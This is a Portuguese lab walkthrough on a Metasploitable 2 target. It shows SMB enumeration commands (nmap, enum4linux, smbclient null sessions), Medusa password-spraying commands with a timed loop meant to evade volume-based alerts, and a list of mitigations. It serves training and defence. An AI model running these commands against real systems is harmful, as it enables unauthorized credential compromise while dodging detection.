# 04 — Cenário 3: Enumeração de Usuários e Password Spraying em SMB

## 1. Objetivo

Compreender o risco da exposição do protocolo **SMB/Samba** (portas `139/tcp` e `445/tcp`) e a diferença entre **força bruta tradicional** e **password spraying**:

- **Força bruta tradicional:** tenta *várias senhas* contra *um único usuário*. Pode acionar rapidamente políticas de bloqueio de conta (*account lockout*).
- **Password spraying:** tenta *uma única senha comum* (ou poucas senhas sazonais/previsíveis) contra *vários usuários* antes de passar para a próxima senha. Essa abordagem reduz a chance de bloquear uma conta específica e passa mais facilmente despercebida sem monitoramento correlacionado.

---

## 2. Etapa 1 — Reconhecimento de Portas e Serviços SMB

```bash
nmap -sV -p 139,445 192.168.56.102
```

Checando compartilhamentos e informações básicas com `smbclient`:

```bash
smbclient -L //192.168.56.102 -N
```

> A opção `-N` tenta listar compartilhamentos usando sessão nula (*null session*), sem senha.

---

## 3. Etapa 2 — Enumeração de Usuários

Em ambientes com Samba mal configurado (como o Metasploitable 2), sessões anônimas permitem enumerar contas do sistema antes de qualquer tentativa de autenticação.

```bash
enum4linux -U 192.168.56.102
```

Ou uma varredura mais completa (compartilhamentos, política de senhas e usuários):

```bash
enum4linux -a 192.168.56.102
```

Também é possível consultar usuários via script NSE do Nmap:

```bash
nmap --script smb-enum-users.nse -p 445 192.168.56.102
```

Com a lista de usuários obtida, organize-a em um arquivo de texto (um usuário por linha) — por exemplo, usando ou adaptando [`wordlists/usuarios.txt`](../wordlists/usuarios.txt).

---

## 4. Etapa 3 — Simulação de *Password Spraying* com Medusa

O Medusa utiliza o módulo **`smbnt`** para autenticação SMB/NTLM. No *password spraying*, **fixa-se uma senha (`-p`)** e **varia-se a lista de usuários (`-U`)**:

```bash
medusa -h 192.168.56.102 \
  -U wordlists/usuarios.txt \
  -p "msfadmin" \
  -M smbnt \
  -t 2
```

Para testar uma lista muito curta de senhas comuns (`wordlists/senhas-spray.txt`), respeitando o conceito de spraying (uma senha por rodada para todos os usuários), recomenda-se rodar uma senha por vez com pausa entre rodadas no ambiente real de auditoria autorizada — por exemplo:

```bash
while IFS= read -r senha; do
  echo "[*] Testando rodada com uma candidata..."
  medusa -h 192.168.56.102 \
    -U wordlists/usuarios.txt \
    -p "$senha" \
    -M smbnt \
    -t 1
  sleep 5
done < wordlists/senhas-spray.txt
```

> **Por que usar `sleep` e `-t 1`?** Em auditorias autorizadas reais, isso evita sobrecarga no controlador de domínio e ilustra a característica central do *password spraying*: espaçamento temporal para evitar disparo de alertas simples baseados em volume por usuário.

---

## 5. Validação Controlada do Acesso

Se uma credencial válida for identificada, confirme o acesso somente em modo leitura com `smbclient`:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

Para verificar se um compartilhamento específico pode ser listado:

```bash
smbclient //192.168.56.102/tmp -U msfadmin -c "ls"
```

---

## 6. Diferenças Entre os Cenários

| Aspecto | Força Bruta Tradicional | Password Spraying |
| --- | --- | --- |
| **Combinação** | 1 usuário × muitas senhas | Muitos usuários × 1 senha por rodada |
| **Risco de lockout** | Alto (bloqueia a conta rapidamente) | Baixo (1 tentativa por conta por ciclo) |
| **Requisito prévio** | Conhecer ou supor 1 conta | Lista prévia de usuários (enumeração) |
| **Detecção típica** | Muitas falhas na mesma conta | Muitas falhas em contas distintas a partir do mesmo IP/origem |

---

## 7. Recomendações de Mitigação

1. **Desabilitar *Null Sessions* e enumeração anônima:** configurar no Samba `restrict anonymous = 2` e `map to guest = never`.
2. **Desabilitar SMBv1** (`server min protocol = SMB2` ou `SMB3`) e exigir criptografia/assinatura SMB (*SMB Signing*).
3. **Detecção correlacionada por origem:** monitorar no SIEM não apenas falhas por conta, mas também **quantidade de contas distintas com falha vindas do mesmo IP** em janelas curtas/médias.
4. **Proibir senhas fracas e previsíveis:** bloquear combinações baseadas no nome da empresa, estação do ano, `123456`, nome de usuário igual à senha, etc.
5. **Isolamento de rede:** nunca expor as portas `139/445` para a internet; restringir acesso SMB via firewall e VPN.
6. **Contas de serviço e privilégios mínimos:** usar senhas longas/aleatórias para contas técnicas e revisar permissões de compartilhamentos regularmente.
